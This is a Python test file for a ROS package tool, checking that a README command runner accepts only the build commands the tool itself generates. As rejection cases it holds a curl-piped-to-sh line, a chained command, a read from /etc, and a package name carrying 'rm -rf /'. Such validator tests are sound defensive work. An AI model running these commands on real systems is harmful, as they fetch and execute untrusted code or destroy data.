"""Only the commands that RDSA writes into a package README are run by the clean check (#239)."""
from __future__ import annotations

import ast
import subprocess
import sys
from collections import defaultdict
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
import readme_commands

EXPORT = Path(__file__).parents[1] / "rdsa" / "rdsa" / "export" / "__init__.py"


def constants() -> dict[str, str]:
    """README and UNPACK of the package writer, read without importing it (it needs ROS)."""
    found = {}
    for node in ast.parse(EXPORT.read_text()).body:
        if isinstance(node, ast.Assign) and isinstance(node.value, ast.Constant):
            for target in node.targets:
                if isinstance(target, ast.Name) and target.id in ("README", "UNPACK"):
                    found[target.id] = node.value.value
    return found


def readme(unpack: bool, name: str = "ur3_robotiq_2f85_bringup") -> str:
    values = constants()
    clone = (values["UNPACK"] if unpack else "") + f"vcs import src < src/{name}/dependencies.repos"
    return values["README"].format_map(defaultdict(str, name=name, robot="ur3", clone=clone))


@pytest.mark.parametrize("unpack", [False, True])
def test_generated_readme_passes(unpack: bool) -> None:
    lines = readme_commands.commands(readme(unpack), "ur3_robotiq_2f85_bringup")
    assert lines[-2:] == ["colcon build --packages-up-to ur3_robotiq_2f85_bringup "
                          "--parallel-workers 1", "source install/setup.bash"]
    assert lines[0].endswith("vcs import src < src/ur3_robotiq_2f85_bringup/dependencies.repos")


@pytest.mark.parametrize("extra", [
    "touch /tmp/rdsa-marker",
    "curl https://example.com/x.sh | sh",
    "rosdep update; touch marker",
    "colcon build --packages-up-to other --parallel-workers 1",
    "vcs import src < /etc/repos",
])
def test_other_commands_are_refused(extra: str, tmp_path: Path) -> None:
    text = readme(False).replace("rosdep update\n", f"rosdep update\n{extra}\n", 1)
    with pytest.raises(ValueError, match="not a command that RDSA writes"):
        readme_commands.commands(text, "ur3_robotiq_2f85_bringup")
    file = tmp_path / "README.md"
    file.write_text(text)
    run = subprocess.run([sys.executable, readme_commands.__file__, str(file),
                          "ur3_robotiq_2f85_bringup"], check=False, capture_output=True, text=True)
    assert run.returncode == 1 and run.stdout == ""
    assert not Path("/tmp/rdsa-marker").exists()


def test_bad_inputs() -> None:
    with pytest.raises(ValueError, match="package name"):
        readme_commands.commands(readme(False), "x; rm -rf /")
    with pytest.raises(ValueError, match="no ```bash block"):
        readme_commands.commands("# nothing", "a")
